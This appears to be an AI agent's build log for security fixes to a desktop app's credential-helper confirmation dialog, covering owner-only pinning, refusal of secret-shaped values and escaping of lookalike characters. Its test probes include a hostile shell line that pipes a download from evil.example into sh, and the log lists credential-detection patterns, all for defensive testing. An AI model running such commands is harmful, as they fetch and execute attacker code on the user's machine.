# Stage 8 fixes build log (2026-12-07)

Branch `app/s8-fixes` from `app/s8-layout` (fa79506). Nothing pushed. Fixes for the independent review of stages 7 and 8 (NEEDS_FIXES, score 72).

**State: done.** Code commit 69b9c47, docs 06cdd02, redaction delta-review fixes c482e78, refuse-or-verbatim dialog 1d276cc (replaces all partial redaction), escaping and limits 62aadb5, backslash and api_key_ lows 1d1f513.

## Web guidance

The owner-approved procedure ran before any frontend edit:
- loaded `modern-web-guidance:modern-web-guidance` and `chrome-devtools-mcp:chrome-devtools`;
- searched "resizable split pane separator keyboard", "observe element resize" and "confirmation modal dialog", one attempt each;
- retrieved `dialog` and `accessibility`.

What the guides shaped:
- the sheet keeps "Not now" as its first control, so focus starts on the safe action;
- the splitter stays a focusable `role="separator"` with `aria-valuenow/min/max`;
- keyboard handling stays on `keydown`, with the save on `keyup`.

Frontend files (`src/renderer`, `src/preload`, `src/shared/auth.ts`) were written only with Write and Edit.

## Findings

**1. HIGH: the renderer could pin a credential helper or plugin dirs by itself.**
- `credential-helper:confirm` now takes only the key. `plugin-dirs:confirm` takes nothing. Neither carries a value.
- Main reads the pending value itself and opens `dialog.showMessageBox` (`src/main/ownerConfirm.ts`, `AppController.confirmCredentialHelper` / `confirmPluginDirs`).
- The dialog buttons are "Not now" and "Use this value". "Not now" is both `defaultId` and `cancelId`, so Enter and Esc never pin.
- A pin happens only when the dialog returns button 1.
- The digest that gets pinned is the one of the value the dialog showed, read before it opened. A settings change while the dialog is open stays pending (tested).
- Only one owner dialog can be open at a time. An empty value, or one over 4096 characters, opens no dialog. These are the old IPC "empty value" and "over-long value" guards, moved to the value main reads, because the IPC no longer carries a value.
- The snapshot's `credentialHelpers.pending` is now `{ file, key, digestPrefix }` (12 hex characters). The renderer never receives the helper value.
- The sheet shows the key, the file and `SHA-256 <prefix>…`, with a "Review in confirmation window…" button.
- Logs name the key, the file, whether the dialog opened and the answer. They never contain the dialog text.
- `smoke.ts` used to confirm plugin dirs directly. It now only logs `smoke.plugin_dirs_pending`, so the smoke path has no way to pin without the owner.

**2. LOW: the raw helper command was shown.** (Superseded twice. The current design is in "Second delta review: refuse or verbatim" below.)
The dialog runs `redactSecrets` on the value:
- `sk-ant-…` becomes `sk-ant-[hidden]`;
- `Bearer <token>` becomes `Bearer [hidden]`;
- a hex run of 32 or more characters is hidden;
- a base64 or URL-safe run of 32 or more characters is hidden when it mixes digits with upper and lower case and does not start with `/`, so plain paths stay readable.

When anything was hidden, the dialog says "Parts that look like secrets are hidden." Control and bidi characters show as `\uXXXX`, so a newline in the value cannot fake an extra line.

**3. MED: "not signed in" was decided from missing fields.**
- A non-empty `email` now counts as `account`.
- A legacy `apiKeySource` (`oauth`, `user`, …) also counts as `account`.
- `gateway` with nothing else counts as `provider`.
- `none` remains only for a plainly empty account, or after an auth error.
- Tested: `none` + `firstParty` + an email with no subscription gives a neutral `claude: signed in` chip and no notice.

**4. MED: an auth failure always pointed at `/login`.**
- When the account or init source is `apiKeyHelper` or `ANTHROPIC_API_KEY`, the notice is `authFailedText(source)`, which names that source and does not mention `/login`. The chip reads `claude: key rejected · <source>`.
- `ChatSession` now keeps the read auth unforced and overlays the failure only when it reports.
- A turn whose result is `success` with `is_error: false`, and with no auth error in that turn, clears the failure, logs `chat.auth_recovered`, and re-arms the notice. Per `sdk.d.ts:6623`, an API-error turn ends as `success` with `is_error: true`, so the failing turn's own result does not clear it (tested).

**5. LOW: an init source of `none` hid an account `apiKeyHelper`.**
`chatAuth` now picks the amber-worthy source from either input first, then the first non-`none` one. Tested.

**6. LOW: the workspace width went stale after a remount.**
- `useElementWidth` now returns a callback ref backed by `ElementWidthTracker`, which disconnects the old observer and observes each new element. The early `missing.length > 0` return used to leave the effect's ref null.
- The tracker is tested with a fake observer.
- The hook itself has no behaviour test, because the repo has no DOM test library.

**7. LOW: every arrow press wrote `state.json`.**
- `PaneSplitterControl` saves the latest width on `keyup`, on blur, or 400 ms after the last press.
- A burst of presses steps from the latest unsaved width, which also fixes stage 8's one-step burst.
- Double-click drops an unsaved width and resets.

**8. Weak tests replaced.**
- `chat-auth`: the old "accountInfo with no account…" test is split.
  - A plainly empty account with no failed turn must show the notice. Deleting `readAccount`'s `kind === 'none'` path fails it.
  - A failure after an empty account must not repeat the notice.
- Splitter:
  - there is no jsdom or happy-dom, so the logic moved to `src/renderer/state/paneSplitterControl.ts` and `paneWidthActions.ts`;
  - tests cover drag on both sides, the right button, arrow direction per side, Home/End, the burst, the keyup/timer/blur saves and the double-click reset;
  - the App `resize`/`commit`/`reset` wiring is tested through `paneWidthActions`.
- IPC: a bad key (empty, unknown, wrong case, non-string, over-long) never reaches the services, and no value is forwarded.
- `isPinnedCredentialHelper` load filter: a bad digest (upper case, short, non-hex), an unknown key or a missing file is dropped.
- Kept as source-text CSS tests, because no behaviour test is possible without a DOM: the splitter position and colour test in `pane-splitter.test.ts`, and the existing CSS tests in `renderer-layout.test.ts` and `chat-cards.test.ts`.

## Red, then green

Before the fixes (new tests only; owner-confirm, pane-splitter and chat-auth also failed to import):

```
not ok 2 - tests/chat-auth.test.ts
not ok 3 - tests/controller.test.ts
not ok 18 - the renderer can only ask main to open an owner dialog: a bad key never reaches the services and no value is forwarded
not ok 5 - tests/owner-confirm.test.ts
not ok 6 - tests/pane-splitter.test.ts
# tests 24  # pass 18  # fail 6
```

Separately, the load-filter test first failed because its fixture lacked `version: 1`. That was a test bug, fixed in the fixture. The filter itself was already correct.

Mutation checks after the fixes. Each mutation was applied, run, then restored:
- drop `readAccount`'s `none` notice: 1 fail;
- reset on `success` ignoring `is_error`: 1 fail;
- no pin load filter: 1 fail;
- pin whatever the dialog answers: 3 fail;
- init source wins again: 1 fail;
- redaction off: 2 fail;
- gate grows on ArrowRight: 3 fail.

## F-secrets block (resolved)

The first commit was blocked by the keel hook:

`[F-secrets] git-guard: blocked - [F-secrets] Staged lines match a secret or private-address pattern: tests/controller.test.ts:193 (generic:api-key-sk), tests/owner-confirm.test.ts:19 (generic:api-key-sk), tests/owner-confirm.test.ts:28 (generic:api-key-sk). Unstage or redact them.`

The lines were fake `sk-ant-` keys used to test the redaction. I stopped and reported. The coordinator then directed the hook's own remedy: the fixtures are built at runtime by `fakeAnthropicKey` in `tests/helpers/fakeSecrets.ts`, and no literal matching the pattern remains in `tests` or `src`. No assertion changed. The commit then passed.

## Delta review fixes (06cdd02 reviewed NEEDS_FIXES 84; superseded by the next section)

All three findings were in `src/main/ownerConfirm.ts`. Each got a red test first; 6 tests failed before the fix (`# tests 18, # pass 12, # fail 6`).

1. **MED: a `Bearer` word could hide shell syntax.**
   - Every rule now matches only the token charset `[A-Za-z0-9._~+/=-]` (RFC 6750 plus `=`), so `$ ( ) | ; & ` + "`" + ` < >`, spaces and quotes are never hidden.
   - The probe `helper --token Bearer $(curl${IFS}-s${IFS}evil.example/p|sh)` displays unchanged.
   - A property test checks, over six inputs, that every shell metacharacter keeps its count once the `[hidden N chars]` markers are removed.
2. **LOW: the long base64 rule hid relative paths.**
   - A run containing `/` is never hidden. Neither is one containing `.`; I added that so hostnames such as `Ev1l-C2Server-attacker-domain.example.com` stay visible.
   - A hidden run of 16 or more characters shows its first 4 and last 4 around `…[hidden N chars]…`. Shorter runs show `[hidden N chars]`.
   - Trade-off: a base64 secret that contains `/` or `.` stays visible.
3. **LOW: some key shapes were missed.**
   - `sk-ant-`, `glpat-`, `xox[abposr]-` and `api_key_`/`apikey_` prefixes now match case-insensitively, whatever the body's case. The prefix stays visible.
   - A URL `user:password@` hides only the password.
   - One test case for each.

Fixtures: still built at runtime in `tests/helpers/fakeSecrets.ts` (`fakeAnthropicKey`, `fakeKey`, `urlWithPassword`). No literal key-shaped string remains; the only matches in `tests` are masked expectations (a prefix plus 4 characters).

Mutation checks, each applied, run, then restored (`cmp` equal):
- `Bearer` back to `[^\s"']+`: 1 fail;
- runs with `/` hidden again: 1 fail;
- prefixes case-sensitive: 1 fail.

Verification after these fixes:
- `keel test -- node --test 'tests/**/*.test.ts'`: 345 tests, 344 pass, 1 skipped, 0 fail.
  - `KEEL-TEST {"run_id":"tr-20261207T172645Z-907a58","count":344,"exit":0,"evidence_id":"tests-20261207T172649Z-5060e66b","submodule_evidence":{}}`
- `npx tsc --noEmit`: exit 0.
- `npm run package`: rebuilt. Fuses read back the same as below. `codesign --verify --deep --strict`: exit 0.
- Not relaunched: the change is in the dialog text only, and the dialog does not open at startup.

## Second delta review: refuse or verbatim (c482e78 reviewed NEEDS_FIXES 88)

Redaction went wrong twice:
- the prefix rules still hid script paths, so `sh Bearer\t../../../../tmp/evil/agent-written-helper.sh` showed as `../.…[hidden]…r.sh`;
- the `/` exemption showed base64 secrets in full.

Partial hiding and owner verification cannot both hold. So the coordinator replaced the design, and all partial redaction (`redactSecrets`, the masks, the token-run rules) is removed.

**New design (`src/main/ownerConfirm.ts`):**
- `assessValue` first checks the 4096-character cap. A longer value is refused as "over 4096 characters" and is not shown; no pattern runs on it.
- **Strong credential shape, so refuse.** The shapes, all case-insensitive: `sk-ant-`, `glpat-`, `xox?-`, `api_key_`/`apikey_` with 16 or more token characters, `Bearer <token>`, a URL with a password, or a JWT (`eyJ…` with two dots).
  - The dialog has only "Close". Its body reads: "This value appears to contain a credential (<kinds>). binnacle will not pin it. Move the secret out of settings (for example into a file or Keychain the helper reads), then reopen binnacle."
  - The value shows with only the matched spans replaced by `[<kind> hidden]`. Nothing can be pinned, so the hiding cannot mislead.
  - The session stays refused.
- **Otherwise, verbatim.** The value is shown in full; only control and bidi characters are escaped.
  - A long hex run, or a 32-character or longer mixed-case base64 run with digits, adds "Contains a long encoded string that may be a secret." under the value, without hiding anything.
  - The owner pins exactly what is shown.
- The controller pins only when the dialog is pinnable and the confirm button came back. A fake dialog that returns the confirm button for a refused value still pins nothing.
- Logs carry `refusedSecretShape`, and no longer the plugin dirs value.
- The same assessment applies to `CLAUDE_CODE_PLUGIN_DIRS`.
- The sheet text now says the command is shown in full only in the confirmation window, and that a value with a credential is not pinned.

**Tests, red first** (`owner-confirm.test.ts` would not import `assessValue`; the IPC-route controller test failed, 11/12):
- Every probe from both reviews is either refused with only "Close", or shown verbatim in full. The probes: the Bearer path, the Bearer host, `api_key_/../`, `xoxb-/../`, the relative script path, a base64 key with `/`, a JWT outside Bearer, `$(…|sh)` behind Bearer, and `sh -c "$(curl …|sh)"`.
- Each strong shape is refused, in upper and lower case, naming its kind and hiding only its span. A value with two kinds names both.
- Plain commands, a host, and shell syntax (`$ ( ) | ; & ` + "`" + ` < >`, quotes) are shown verbatim with no warning. A base64 run with `/` and a 40-hex run are shown verbatim with the warning line.
- The over-4096 value is refused before any pattern runs and is not shown.
- Through `registerIpc` wired to a real controller, `credential-helper:confirm` (with and without extra arguments) and `plugin-dirs:confirm` cannot pin a refused value, even though the fake dialog answers "Use this value". The session stays refused.
- Fixtures are built at runtime (`fakeAnthropicKey`, `fakeKey`, `urlWithPassword`, `fakeJwt` in `tests/helpers/fakeSecrets.ts`).

Mutation checks, each applied, run, then restored (`cmp` equal):
- the controller ignores `pinnable`: 1 fail;
- no cap before the patterns: 1 fail;
- the Bearer shape is dropped: 1 fail;
- a refused dialog keeps the pin button: 5 fail.

Verification:
- `keel test -- node --test 'tests/**/*.test.ts'`: 347 tests, 346 pass, 1 skipped, 0 fail.
  - `KEEL-TEST {"run_id":"tr-20261207T173230Z-436982","count":346,"exit":0,"evidence_id":"tests-20261207T173234Z-81d16667","submodule_evidence":{}}`
- `npx tsc --noEmit`: exit 0.
- `npm run package`: rebuilt. Fuses read back the same as below. `codesign --verify --deep --strict`: exit 0.
- Not relaunched: the change is in the dialog only, and the dialog does not open at startup.

## Third delta review: escaping and limits (1d276cc reviewed NEEDS_FIXES 86)

All four findings were in `src/main/ownerConfirm.ts`. Each got a red test first; 7 tests failed before the fix (`# tests 12, # pass 5, # fail 7`).

1. **MED: invisible and lookalike characters got through.**
   - The denylist is replaced by an allowlist. Every code point outside printable ASCII 0x20–0x7E is shown as `\u{XXXX}`. That covers NBSP, U+2060, U+FEFF, U+00AD, U+034F, U+061C, U+3164, the tag character U+E0041, U+FE0F, and Cyrillic `е` (U+0435) in `kеy`.
   - When anything was escaped, the dialog adds "Contains non-ASCII characters (shown escaped). Check the path carefully."
   - Tests: each listed character, plus a lookalike path whose value line differs from the real one. Newlines and tabs now show as `\u{000A}` and `\u{0009}`.
2. **LOW: Bearer needed a space or tab.** `Bearer` followed by any `\s` (NBSP, `\v`, `\f`, U+2003, U+3000, U+205F) and then a token now refuses. Tested.
3. **LOW: `api_key_` refused ordinary paths.**
   - The shape is now `api_?key_[A-Za-z0-9]{24,}\b`, case-insensitive.
   - `/Users/owner/api_key_helpers_directory/run` and `/opt/api_key_rotation_scripts_for_the_team/run.sh` are shown verbatim and can be pinned.
   - `api_key_` followed by 32 letters and digits refuses.
4. **Unverified: an NSAlert may not scroll long detail text.**
   - A value over 1024 characters is refused before any pattern runs, with "Value too long to review here (N chars). Shorten it in settings." The value is not shown.
   - Tested at 1024 (pinnable, shown in full) and 1025 (refused).
   - The 4096 IPC/settings cap still applies before the dialog.
   - Whether NSAlert scrolls was not checked in a live window.

Mutation checks, each applied, run, then restored (`cmp` equal):
- all non-ASCII allowed: 3 fail;
- `Bearer` only before a space or tab: 1 fail;
- the old loose `api_key_` run: 1 fail;
- review limit back to 4096: 1 fail.

Verification:
- `keel test -- node --test 'tests/**/*.test.ts'`: 351 tests, 350 pass, 1 skipped, 0 fail.
  - `KEEL-TEST {"run_id":"tr-20261207T173607Z-96473c","count":350,"exit":0,"evidence_id":"tests-20261207T173611Z-65b3b5ce","submodule_evidence":{}}`
- `npx tsc --noEmit`: exit 0.
- `npm run package`: rebuilt. Fuses read back the same as below. `codesign --verify --deep --strict`: exit 0.
- Not relaunched: the change is in the dialog only, and the dialog does not open at startup.

## Fourth review: PASS 91, two lows fixed (1d1f513)

Each got a red test first; 2 tests failed before the fix (`# tests 14, # pass 12, # fail 2`).

1. **A literal backslash was not escaped,** so the text `\u{0435}` looked like an escaped Cyrillic `е`. A backslash now shows as `\u{005C}` and adds the non-ASCII warning. Tested: a real tab against the literal text `\u{0009}`, and a real `е` against the literal text `\u{0435}`. Each pair now renders differently.
2. **`api_key_` missed `api_key_<26 alnum>_live` and keys with `-` inside.**
   - The shape is now `api_?key_[A-Za-z0-9_-]{24,}`, case-insensitive, with lookaheads requiring at least one digit and one letter.
   - Both shapes refuse.
   - `/Users/owner/api_key_helpers_directory/run` and `/opt/api_key_rotation_scripts_for_the_team/run.sh` (no digit) can still be pinned.

Verification:
- `keel test -- node --test 'tests/**/*.test.ts'`: 353 tests, 352 pass, 1 skipped, 0 fail.
  - `KEEL-TEST {"run_id":"tr-20261207T173839Z-794d62","count":352,"exit":0,"evidence_id":"tests-20261207T173844Z-fae95514","submodule_evidence":{}}`
- `npx tsc --noEmit`: exit 0.
- `npm run package`: rebuilt. `codesign --verify --deep --strict`: exit 0.

## Verification

- `keel test -- node --test 'tests/**/*.test.ts'`: 343 tests, 342 pass, 1 skipped (keel checkout not present), 0 fail.
  - `KEEL-TEST {"run_id":"tr-20261207T172010Z-5e4c97","count":342,"exit":0,"evidence_id":"tests-20261207T172014Z-f5b3a2d4","submodule_evidence":{}}`
- `npx tsc --noEmit`: exit 0.
- `npm run package`: built `out/mac-arm64/binnacle.app` (electron 45.6.1, ad-hoc signed).
- Fuses read back, the same as stage 8:
  - RunAsNode Disabled
  - EnableCookieEncryption Disabled
  - EnableNodeOptionsEnvironmentVariable Disabled
  - EnableNodeCliInspectArguments Disabled
  - EnableEmbeddedAsarIntegrityValidation Enabled
  - OnlyLoadAppFromAsar Enabled
  - LoadBrowserProcessSpecificV8Snapshot Disabled
  - GrantFileProtocolExtraPrivileges Disabled
  - WasmTrapHandlers Enabled
- `codesign --verify --deep --strict out/mac-arm64/binnacle.app`: exit 0.
- Packaged launch, for the startup log only. No chat was started and no dialog was pressed.
  - The log showed `app.start` (packaged, pid 98322), `renderer.loaded {"url":"app://binnacle/index.html"}`, `runtime.ready`, `first_launch.state` (`dataDirsConfirmed: true`), `projects.loaded`, `app.services_ready`, `probe.claude_version` (`2.1.337 (Claude Code)`) and `gate.read`.
  - No `credential_helper.confirm` or `plugin_dirs.confirm` line was logged (count 0), so no owner dialog opened by itself.
  - Quit with `osascript -e 'quit app "binnacle"'` logged `app.quit_running {"running":0}`, `app.sessions_closed`, `app.quit {"exitCode":0}`.
  - `ps -axo pid,ppid,pgid,command | grep -E "binnacle.app|spawn-helper|^ *98322 "` then exited 1: no processes left.

## Not done

- The native dialogs were not driven in a live window. Pressing them is the owner's act, and the tests use a fake dialog.
- `useElementWidth` and the `PaneSplitter` DOM listeners have no DOM test.
